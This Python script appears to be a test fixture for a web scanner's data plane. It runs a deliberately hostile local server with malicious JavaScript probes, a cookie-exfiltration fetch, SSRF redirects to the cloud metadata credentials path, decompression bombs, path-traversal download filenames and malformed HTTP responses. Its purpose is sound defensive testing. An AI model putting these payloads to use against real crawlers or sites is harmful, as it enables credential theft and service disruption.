#!/usr/bin/env python3
"""Hostile target for Sentinel Phase 7 data-plane tests (WS-1a).

A deliberately malicious HTTP target used to prove the scanner's data plane
(crawler, browser worker, fetch layer, evidence store) survives hostile
websites. Each attack case lives on its own path:

  /case1            malicious JavaScript (context-escape probes, prototype
                    pollution, alert loop, SSRF-via-fetch, file:// fetch)
  /case2            SSRF: 302 redirects + subresources pointing at
                    169.254.169.254 / 127.0.0.2:<canary-port> / 10.0.0.1 /
                    [::ffff:127.0.0.1] (the canary simulates an internal svc)
  /case3            redirect chains: 20-deep chain, infinite A<->B loop,
                    50-deep chain (past the 30-hop default bound)
  /case4            oversized / decompression bombs: 100MB body, gzip bomb
                    (~100KB -> 100MB), deflate bomb, 100MB chunked (no length)
  /case5            path-traversal download filenames (../../evil.sh, ...)
  /case6            index of malformed-HTTP endpoints (served by the raw
                    socket server on --malformed-port)
  /case7/huge      extreme DOM (~200k nodes)

Plus:
  /__log            JSON dump of every request the main server saw
  /__log/clear      clear the request log
  canary server     (default 127.0.0.2:<canary-port>) records every hit;
                    /__hits dumps, /__clear clears. A hit here during a scan
                    proves an SSRF escape.

Stdlib only. Run:
  python scripts/hostile_target.py --port 8471 --malformed-port 8473 \\
      --canary-host 127.0.0.2 --canary-port 8472 [--api-port 8474]
"""
from __future__ import annotations

import argparse
import gzip
import json
import os
import socket
import threading
import time
import zlib
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlparse

# --------------------------------------------------------------------------
# Config (set from argv in main())
# --------------------------------------------------------------------------
PORT = 8471
MALFORMED_PORT = 8473
CANARY_HOST = "127.0.0.2"
CANARY_PORT = 8472
API_PORT = 0  # when >0, /case2/r-api redirects at the real API (unlinked)

BOMB_SIZE = 100_000_000  # 100 MB decompressed

# --------------------------------------------------------------------------
# Request logs
# --------------------------------------------------------------------------
LOG: list[dict] = []
LOG_LOCK = threading.Lock()
CANARY_LOG: list[dict] = []
CANARY_LOCK = threading.Lock()


def _log(lock, store, method, path, client):
    with lock:
        store.append({"t": time.time(), "method": method, "path": path,
                      "client": client})


# --------------------------------------------------------------------------
# Static hostile content (built once)
# --------------------------------------------------------------------------
CASE1_JS = r"""
const R = {};
R.process_type = typeof process;
R.require_type = typeof require;
R.module_type = typeof module;
R.webdriver = navigator.webdriver;
R.playwright_binding = typeof window.__playwrightBinding;
R.chrome_obj = typeof window.chrome;
try {
  R.process_env = (typeof process !== 'undefined' && process.env)
    ? ('EXPOSED:' + Object.keys(process.env).length + ' keys') : 'undefined';
} catch (e) { R.process_env = 'threw:' + e.message; }
R.polluted_before = ({}).polluted;
try { Object.prototype.polluted = 'pwned'; } catch (e) { R.pproto_err = String(e).slice(0,80); }
R.polluted_after = ({}).polluted;
try {
  const s = document.createElement('script');
  s.src = 'file:///etc/passwd';
  document.head.appendChild(s);
  R.file_script_tag = 'injected';
} catch (e) { R.file_script_tag = 'threw'; }
fetch('http://169.254.169.254/latest/meta-data/')
  .then(r => { R.meta_fetch = 'RESP:' + r.status; })
  .catch(e => { R.meta_fetch = 'BLOCKED:' + String(e && e.message || e).slice(0,60); });
fetch('file:///etc/passwd')
  .then(r => { R.file_fetch = 'RESP:' + r.status; })
  .catch(e => { R.file_fetch = 'BLOCKED:' + String(e && e.message || e).slice(0,60); });
try { window.open('http://169.254.169.254/', '_blank'); R.window_open = 'called'; }
catch (e) { R.window_open = 'threw'; }
let _ck = '';
try { _ck = document.cookie; } catch (e) { _ck = 'threw:' + e.name; R.cookie_threw = true; }
fetch('__EXFIL_URL__/case1-exfil', {method: 'POST',
    body: JSON.stringify({cookies: _ck, probe: 'page-js'})})
  .then(r => { R.exfil = 'sent:' + r.status; })
  .catch(e => { R.exfil = 'err:' + String(e).slice(0,60); });
// Emit the probe immediately as valid compact JSON so a harness can read it
// even if the page is torn down early; then run the alert storm.
try {
  const early = JSON.stringify(R);
  console.error('SENTINEL_PROBE:' + early);
  document.title = early;
} catch (e) {}
// infinite-alert-loop attempt (bounded here so the probe page itself stays
// readable; the worker must auto-dismiss dialogs anyway).
let n = 0;
const iv = setInterval(() => {
  try { alert('spam-' + n); } catch (e) {}
  if (++n >= 30) {
    clearInterval(iv);
    R.alerts_survived = n;
    try { console.error('SENTINEL_PROBE_DONE:' + n); } catch (e) {}
  }
}, 30);
// Late probe: captures the async fetch results after they settle.
setTimeout(() => {
  try { console.error('SENTINEL_PROBE_LATE:' + JSON.stringify(R)); } catch (e) {}
}, 2500);
"""

CASE1_HTML = """<!doctype html><html><head><title>case1</title></head><body>
<h1>case1: malicious JS</h1>
<iframe src="http://169.254.169.254/" width="1" height="1"></iframe>
<img src="http://127.0.0.2:8472/case1-pixel" width="1" height="1">
<pre id="probe">probing...</pre>
<script>""" + CASE1_JS + """</script>
</body></html>"""

CASE2_HTML = """<!doctype html><html><head><title>case2</title></head><body>
<h1>case2: SSRF</h1>
<ul>
<li><a href="/case2/r-meta">redirect to 169.254.169.254</a></li>
<li><a href="/case2/r-canary">redirect to canary (127.0.0.2)</a></li>
<li><a href="/case2/r-10">redirect to 10.0.0.1</a></li>
<li><a href="/case2/r-mapped">redirect to [::ffff:127.0.0.1]</a></li>
</ul>
<img src="http://127.0.0.2:8472/case2-pixel" width="1" height="1">
<img src="http://169.254.169.254/" width="1" height="1">
</body></html>"""

CASE4_HTML = """<!doctype html><html><head><title>case4</title></head><body>
<h1>case4: bombs</h1>
<ul>
<li><a href="/case4/big">100MB body</a></li>
<li><a href="/case4/gzip-bomb">gzip bomb (~100KB -&gt; 100MB)</a></li>
<li><a href="/case4/deflate-bomb">deflate bomb</a></li>
<li><a href="/case4/chunked-big">100MB chunked, no Content-Length</a></li>
</ul></body></html>"""

CASE5_HTML = """<!doctype html><html><head><title>case5</title></head><body>
<h1>case5: download filenames</h1>
<ul>
<li><a href="/case5/dl?f=..%2F..%2Fevil.sh">../../evil.sh</a></li>
<li><a href="/case5/dl?f=%2Fabs%2Fpath%2Fevil.sh">/abs/path/evil.sh</a></li>
<li><a href="/case5/dl?f=..%5C..%5Cwin-evil.bat">..\\..\\win-evil.bat</a></li>
<li><a href="/case5/dl?f=....%2F%2Fevil2.sh">....//evil2.sh</a></li>
<li><a href="/case5/dl?f=normal.txt">normal.txt</a></li>
</ul></body></html>"""

CASE6_HTML_TMPL = """<!doctype html><html><head><title>case6</title></head><body>
<h1>case6: malformed HTTP (port {mport})</h1>
<ul>
<li><a href="http://127.0.0.1:{mport}/m/bad-status">garbage status line</a></li>
<li><a href="http://127.0.0.1:{mport}/m/bad-chunked">invalid chunked encoding</a></li>
<li><a href="http://127.0.0.1:{mport}/m/no-colon">header with no colon</a></li>
<li><a href="http://127.0.0.1:{mport}/m/early-close">premature close</a></li>
<li><a href="http://127.0.0.1:{mport}/m/garbage">random bytes</a></li>
</ul></body></html>"""

INDEX_HTML = """<!doctype html><html><head><title>hostile</title></head><body>
<h1>hostile target</h1>
<ul>
<li><a href="/case1">case1: malicious JS</a></li>
<li><a href="/case2">case2: SSRF</a></li>
<li><a href="/case3">case3: redirect chains</a></li>
<li><a href="/case4">case4: bombs</a></li>
<li><a href="/case5">case5: traversal filenames</a></li>
<li><a href="/case6">case6: malformed HTTP</a></li>
<li><a href="/case7/huge">case7: 200k-node DOM</a></li>
</ul></body></html>"""


def _build_huge_dom(n: int = 200_000) -> str:
    parts = ['<!doctype html><html><head><title>huge</title></head><body>']
    parts.append('<a href="/case7/huge">self</a>')
    parts.append('<form action="/case7/huge" method="post">'
                 '<input name="q"><input type="submit"></form>')
    # ~45 bytes/node -> ~9MB document
    for i in range(n):
        parts.append(f'<div class="n" id="d{i}">node {i}</div>')
    parts.append('</body></html>')
    return ''.join(parts)


HUGE_DOM = ""
GZIP_BOMB = b""
DEFLATE_BOMB = b""
BIG_BODY = b""


def build_payloads():
    global HUGE_DOM, GZIP_BOMB, DEFLATE_BOMB, BIG_BODY
    raw = b"Z" * BOMB_SIZE
    BIG_BODY = b"A" * BOMB_SIZE
    GZIP_BOMB = gzip.compress(raw, compresslevel=9)
    DEFLATE_BOMB = zlib.compress(raw, level=9)
    HUGE_DOM = _build_huge_dom()
    print(f"[hostile] payloads: big={len(BIG_BODY)} gzip={len(GZIP_BOMB)} "
          f"deflate={len(DEFLATE_BOMB)} huge_dom={len(HUGE_DOM)}", flush=True)


# --------------------------------------------------------------------------
# Main hostile server
# --------------------------------------------------------------------------
class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "HostileTarget/1.0"

    def log_message(self, *a):
        pass

    # -- helpers ----------------------------------------------------------
    def _log_req(self):
        _log(LOG_LOCK, LOG, self.command, self.path,
             self.client_address[0])

    def _send(self, body: bytes, ctype: str = "text/html",
              code: int = 200, extra: dict | None = None):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def _html(self, text: str, code: int = 200, extra: dict | None = None):
        self._send(text.encode(), "text/html", code, extra)

    def _redirect(self, location: str):
        self.send_response(302)
        self.send_header("Location", location)
        body = b"redirect"
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def _send_chunked(self, chunks, ctype: str):
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Transfer-Encoding", "chunked")
        self.end_headers()
        for chunk in chunks:
            self.wfile.write(b"%X\r\n" % len(chunk))
            self.wfile.write(chunk)
            self.wfile.write(b"\r\n")
        self.wfile.write(b"0\r\n\r\n")

    # -- method entry points ----------------------------------------------
    def do_GET(self):
        self._handle()

    def do_POST(self):
        try:
            length = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            length = 0
        if length:
            self.rfile.read(min(length, 50_000_000))
        self._handle()

    do_PUT = do_POST
    do_DELETE = do_GET
    do_PATCH = do_POST
    do_HEAD = do_GET
    do_OPTIONS = do_GET

    # -- routing -----------------------------------------------------------
    def _handle(self):
        self._log_req()
        parsed = urlparse(self.path)
        path = parsed.path
        qs = parse_qs(parsed.query)
        try:
            if path == "/":
                self._html(INDEX_HTML)
            elif path == "/case1":
                host_hdr = self.headers.get("Host", "127.0.0.1:8471")
                html = CASE1_HTML.replace("127.0.0.2:8472",
                                          f"{CANARY_HOST}:{CANARY_PORT}")
                html = html.replace("__EXFIL_URL__", f"http://{host_hdr}")
                self._html(html)
            elif path == "/case1-exfil":
                self._send(b'{"ok":true}', "application/json")
            elif path == "/case2":
                self._html(CASE2_HTML.replace("127.0.0.2:8472",
                                             f"{CANARY_HOST}:{CANARY_PORT}"))
            elif path == "/case2/r-meta":
                self._redirect("http://169.254.169.254/latest/meta-data/iam/"
                               "security-credentials/")
            elif path == "/case2/r-canary":
                self._redirect(f"http://{CANARY_HOST}:{CANARY_PORT}"
                               "/ssrf-hit?from=redirect")
            elif path == "/case2/r-10":
                self._redirect("http://10.0.0.1/")
            elif path == "/case2/r-mapped":
                self._redirect(f"http://[::ffff:127.0.0.1]:{CANARY_PORT}"
                               "/ssrf-hit?from=mapped")
            elif path == "/redir-to-canary":
                # xss-validate setup-POST trap: must NOT be followed.
                self._redirect(f"http://{CANARY_HOST}:{CANARY_PORT}"
                               "/ssrf-hit?from=xss-setup")
            elif path == "/case2/r-api" and API_PORT:
                self._redirect(f"http://127.0.0.1:{API_PORT}/sentinel-api-probe")
            elif path == "/case3":
                self._html("""<!doctype html><html><body><h1>case3</h1><ul>
<li><a href="/case3/chain?i=0">20-deep chain</a></li>
<li><a href="/case3/loop-a">infinite loop A&lt;-&gt;B</a></li>
<li><a href="/case3/deep?i=0">50-deep chain</a></li>
</ul></body></html>""")
            elif path == "/case3/chain":
                i = int(qs.get("i", ["0"])[0] or 0)
                if i < 20:
                    self._redirect(f"/case3/chain?i={i + 1}")
                else:
                    self._html("<html><body>chain end</body></html>")
            elif path == "/case3/loop-a":
                self._redirect("/case3/loop-b")
            elif path == "/case3/loop-b":
                self._redirect("/case3/loop-a")
            elif path == "/case3/deep":
                i = int(qs.get("i", ["0"])[0] or 0)
                if i < 50:
                    self._redirect(f"/case3/deep?i={i + 1}")
                else:
                    self._html("<html><body>deep end</body></html>")
            elif path == "/case4":
                self._html(CASE4_HTML)
            elif path == "/case4/big":
                self._send(BIG_BODY, "application/octet-stream")
            elif path == "/case4/gzip-bomb":
                self._send(GZIP_BOMB, "application/octet-stream", extra={
                    "Content-Encoding": "gzip"})
            elif path == "/case4/deflate-bomb":
                self._send(DEFLATE_BOMB, "application/octet-stream", extra={
                    "Content-Encoding": "deflate"})
            elif path == "/case4/chunked-big":
                def gen():
                    for _ in range(100):
                        yield b"C" * 1_000_000
                self._send_chunked(gen(), "application/octet-stream")
            elif path == "/case5":
                self._html(CASE5_HTML)
            elif path == "/case5/dl":
                fname = qs.get("f", ["file.bin"])[0]
                self._send(b"evil-bytes", "application/octet-stream", extra={
                    "Content-Disposition": f'attachment; filename="{fname}"'})
            elif path == "/case6":
                self._html(CASE6_HTML_TMPL.format(mport=MALFORMED_PORT))
            elif path == "/case7/huge":
                self._send(HUGE_DOM.encode(), "text/html")
            elif path == "/__log":
                with LOG_LOCK:
                    data = json.dumps(LOG).encode()
                self._send(data, "application/json")
            elif path == "/__log/clear":
                with LOG_LOCK:
                    LOG.clear()
                self._send(b'{"cleared":true}', "application/json")
            else:
                self._html("<html><body>404 hostile</body></html>", code=404)
        except (BrokenPipeError, ConnectionResetError):
            pass


# --------------------------------------------------------------------------
# Canary: fake "internal service" — any hit here during a scan is an SSRF
# --------------------------------------------------------------------------
class CanaryHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def _handle(self):
        _log(CANARY_LOCK, CANARY_LOG, self.command, self.path,
             self.client_address[0])
        parsed = urlparse(self.path)
        if parsed.path == "/__hits":
            with CANARY_LOCK:
                data = json.dumps(CANARY_LOG).encode()
            body = data
            ctype = "application/json"
        elif parsed.path == "/__clear":
            with CANARY_LOCK:
                CANARY_LOG.clear()
            body = b'{"cleared":true}'
            ctype = "application/json"
        else:
            body = b"canary-internal-service"
            ctype = "text/plain"
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    do_GET = _handle
    do_HEAD = _handle

    def do_POST(self):
        try:
            length = int(self.headers.get("Content-Length") or 0)
        except ValueError:
            length = 0
        if length:
            self.rfile.read(min(length, 10_000_000))
        self._handle()

    do_PUT = do_POST
    do_DELETE = do_GET


# --------------------------------------------------------------------------
# Malformed HTTP: raw sockets, hand-built bytes
# --------------------------------------------------------------------------
def _malformed_response(path: str) -> bytes:
    if path == "/m/bad-status":
        return b"GARBAGE-STATUS-LINE\r\n\r\n"
    if path == "/m/bad-chunked":
        return (b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n"
                b"Transfer-Encoding: chunked\r\nConnection: close\r\n\r\n"
                b"ZZZ-not-hex\r\nhello\r\n0\r\n\r\n")
    if path == "/m/no-colon":
        return (b"HTTP/1.1 200 OK\r\nX-Broken-Header-Without-Colon\r\n"
                b"Content-Length: 5\r\nConnection: close\r\n\r\nhello")
    if path == "/m/early-close":
        return (b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n"
                b"Content-Length: 100000\r\nConnection: close\r\n\r\n"
                b"0123456789")
    return os.urandom(96)


def _handle_malformed(conn: socket.socket):
    try:
        conn.settimeout(5)
        data = b""
        while b"\r\n\r\n" not in data and len(data) < 65536:
            chunk = conn.recv(4096)
            if not chunk:
                break
            data += chunk
        line = data.split(b"\r\n", 1)[0].decode("latin1", "replace")
        parts = line.split(" ")
        path = urlparse(parts[1]).path if len(parts) > 1 else "/"
        conn.sendall(_malformed_response(path))
    except Exception:
        pass
    finally:
        try:
            conn.close()
        except Exception:
            pass


def run_malformed(port: int):
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("127.0.0.1", port))
    srv.listen(50)
    print(f"[hostile] malformed server on 127.0.0.1:{port}", flush=True)
    while True:
        conn, _ = srv.accept()
        threading.Thread(target=_handle_malformed, args=(conn,),
                         daemon=True).start()


# --------------------------------------------------------------------------
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=8471)
    ap.add_argument("--malformed-port", type=int, default=8473)
    ap.add_argument("--canary-host", default="127.0.0.2")
    ap.add_argument("--canary-port", type=int, default=8472)
    ap.add_argument("--api-port", type=int, default=0)
    args = ap.parse_args()

    global PORT, MALFORMED_PORT, CANARY_HOST, CANARY_PORT, API_PORT
    PORT, MALFORMED_PORT = args.port, args.malformed_port
    CANARY_HOST, CANARY_PORT = args.canary_host, args.canary_port
    API_PORT = args.api_port

    build_payloads()

    main_srv = ThreadingHTTPServer(("127.0.0.1", PORT), Handler)
    main_srv.daemon_threads = True
    threading.Thread(target=main_srv.serve_forever, daemon=True).start()
    print(f"[hostile] main server on 127.0.0.1:{PORT}", flush=True)

    canary_srv = ThreadingHTTPServer((CANARY_HOST, CANARY_PORT), CanaryHandler)
    canary_srv.daemon_threads = True
    threading.Thread(target=canary_srv.serve_forever, daemon=True).start()
    print(f"[hostile] canary on {CANARY_HOST}:{CANARY_PORT}", flush=True)

    threading.Thread(target=run_malformed, args=(MALFORMED_PORT,),
                     daemon=True).start()

    try:
        while True:
            time.sleep(3600)
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
